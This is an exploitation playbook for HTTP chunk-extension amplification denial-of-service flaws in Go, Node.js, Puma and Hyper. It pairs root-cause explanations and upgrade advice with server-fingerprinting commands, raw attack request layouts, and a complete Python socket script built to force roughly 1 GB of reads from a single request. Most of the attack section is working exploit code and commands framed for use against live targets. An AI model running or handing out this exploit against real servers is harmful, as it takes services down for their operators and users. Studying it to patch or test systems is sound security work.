# HTTP Chunk Extension Amplification DoS (Go, Node.js, Rust, Puma)

## Overview

Family of DoS vulnerabilities across Go `net/http`, Node.js/llhttp, Hyper for Rust, and Puma for Rails caused by improper handling of HTTP/1.1 chunk extensions. Two types: (1) no limit on extension size (Node.js — CVE-2024-22019), allowing unlimited data streaming with no timeout or body-size check; (2) high per-chunk limit exploitable with 1-byte chunks (Go — CVE-2023-39326), amplifying server-side reads 4096x — forcing >1 GB I/O per single HTTP request.

## Indicators of Vulnerability

- `Server:` or `X-Powered-By:` reveals Go, Node.js/Express, Puma, or Hyper
- Go version below 1.21.5 or 1.20.12
- Node.js version predating February 2024 security release
- Puma version below 6.4.2 (v6) or 5.6.8 (v5)
- Hyper (Rust) below 1.1.0
- Server accepts `Transfer-Encoding: chunked` on POST/PUT endpoints
- No WAF or reverse proxy (nginx >= 1.19.2, Apache httpd) terminating chunked encoding before backend

## Exploitation Methodology

1. **Fingerprint server.** Retrieve response headers to identify HTTP library/runtime and version.

2. **Confirm chunked encoding accepted.** Send minimal valid chunked POST. 200 or application-level response (not 400/411) confirms server parses chunked bodies.

3. **Select attack variant.**
 - Go: craft 1-byte-chunk + 4096-byte-extension amplification payload.
 - Node.js/llhttp: stream unbounded chunk extension with no terminator.
 - Puma/Hyper: same pattern as Go.

4. **Deliver payload over persistent TCP connection.** For Go: stream all 262,144 chunks in one request. For Node.js: hold connection open, continue writing extension data.

5. **Observe resource exhaustion.** CPU and memory spike; legitimate requests stall or time out.

## Example Requests and Responses

### Reconnaissance

```bash
curl -sI "https://target.example.com/" | grep -i "server\|x-powered-by"

# Confirm chunked encoding accepted
curl -X POST \
  -H "Transfer-Encoding: chunked" \
  --data-binary $'1\r\na\r\n0\r\n\r\n' \
  "https://target.example.com/"

go version
node --version
bundle show puma
```

### Go CVE-2023-39326 — 4096x Amplification Payload

Each chunk carries 1 byte of data preceded by ~4096-byte extension. Go's `bufio.Reader` reads full 4097-byte line per chunk but `chunkedReader.Read` returns `n=1`. Server's auto-discard loop (`io.CopyN` with `maxPostHandlerReadBytes` ≈ 262,144 bytes) iterates 262,144 times — each consuming 4097 bytes — total server-side read of 4096 × 262,144 = **1 GB** per request.

```
POST / HTTP/1.1
Host: target.example.com
Transfer-Encoding: chunked

1;aaaa[...4092 more 'a' characters...]\r\n   ← 1-byte chunk with ~4096-byte extension
X\r\n                                         ← single data byte
1;aaaa[...4092 more 'a' characters...]\r\n   ← repeat; each costs 4097 bytes server-side
X\r\n
... (repeat 262,144 times total)
0\r\n
\r\n
```

Root cause — Go's auto-discard:

```go
// net/http/server.go — Go discards unread request body for old HTTP client compat
if w.req.ContentLength != 0 && !w.closeAfterReply && !w.fullDuplex {
    _, err := io.CopyN(io.Discard, w.reqBody, maxPostHandlerReadBytes+1)
    // Loop runs 262,144 times × 4097 bytes = ~1 GB
}
```

Extension stripping happens AFTER full line is read:

```go
// net/http/internal/chunked.go — too late, read already occurred
func removeChunkExtension(p []byte) ([]byte, error) {
    p, _, _ = bytes.Cut(p, semi) // discards after ';' but buffer already consumed 4096+ bytes
    return p, nil
}
```

### Node.js CVE-2024-22019 — Unbounded Extension Stream

`llhttp_settings_t` had `on_chunk_extension_name` and `on_chunk_extension_value` callbacks set to `nullptr`. No length counter incremented → neither max-body-size checks nor request timeouts applied to extension data.

```
POST / HTTP/1.1
Host: target.example.com
Transfer-Encoding: chunked

1;extension=AAAAAAAAAAAAAAAAAAAAAAAAA...  ← chunk size '1', extension never ends
                                          ← Node.js reads indefinitely
```

## Validation and Impact Demonstration

### CONFIRM

```bash
# Well-formed chunked request with benign extension; 200 confirms parsing active
curl -v -X POST \
  -H "Transfer-Encoding: chunked" \
  --data-binary $'1;ext=test\r\na\r\n0\r\n\r\n' \
  "https://target.example.com/"
```

### EXPLOIT — Single-Request 1 GB Read (Go)

```python
import socket

HOST = "target.example.com"
PORT = 443

chunk_extension = b"a" * 4096
single_chunk = b"1;" + chunk_extension + b"\r\nX\r\n"
num_chunks = 262144
body = single_chunk * num_chunks + b"0\r\n\r\n"

request = (
    b"POST / HTTP/1.1\r\n"
    b"Host: " + HOST.encode() + b"\r\n"
    b"Transfer-Encoding: chunked\r\n"
    b"Connection: close\r\n"
    b"\r\n"
    + body
)

with socket.create_connection((HOST, PORT)) as s:
    s.sendall(request)
    response = s.recv(4096)
    print(response.decode(errors="replace"))
```

### POC — Measure Response Latency Delta

```bash
# Baseline
time curl -s -o /dev/null -X POST \
  -H "Content-Length: 1" --data "a" "https://target.example.com/"

# Amplified
time curl -s -o /dev/null -X POST \
  -H "Transfer-Encoding: chunked" \
  --data-binary @amplified_payload.bin \
  "https://target.example.com/"
```

## Key Takeaways

- Root cause across all affected libraries: RFC 9112 guidance to "limit total length of chunk extensions" is **SHOULD** (advisory), not **MUST** — enforcement skipped by implementors.
- Go's 4096x amplification: interaction between `chunkedReader.Read` reporting only data bytes (`n=1`) and server's auto-discard loop iterating `maxPostHandlerReadBytes` times — 1 GB forced read from single request = P2 High.
- Node.js/llhttp variant unbounded — attacker controls total data read, limited only by connection throughput.
- Vulnerability does NOT trigger in Go when `ResponseController.EnableFullDuplex` is active (Go 1.21+, rarely used).
- Fixes: upgrade to Go >= 1.21.5/1.20.12 (CVE-2023-39326), Node.js February 2024 release (CVE-2024-22019), Puma >= 6.4.2/5.6.8 (CVE-2024-21647), Hyper >= 1.1.0; or place reverse proxy (nginx >= 1.19.2, Apache httpd) terminating chunked encoding in front of backend.
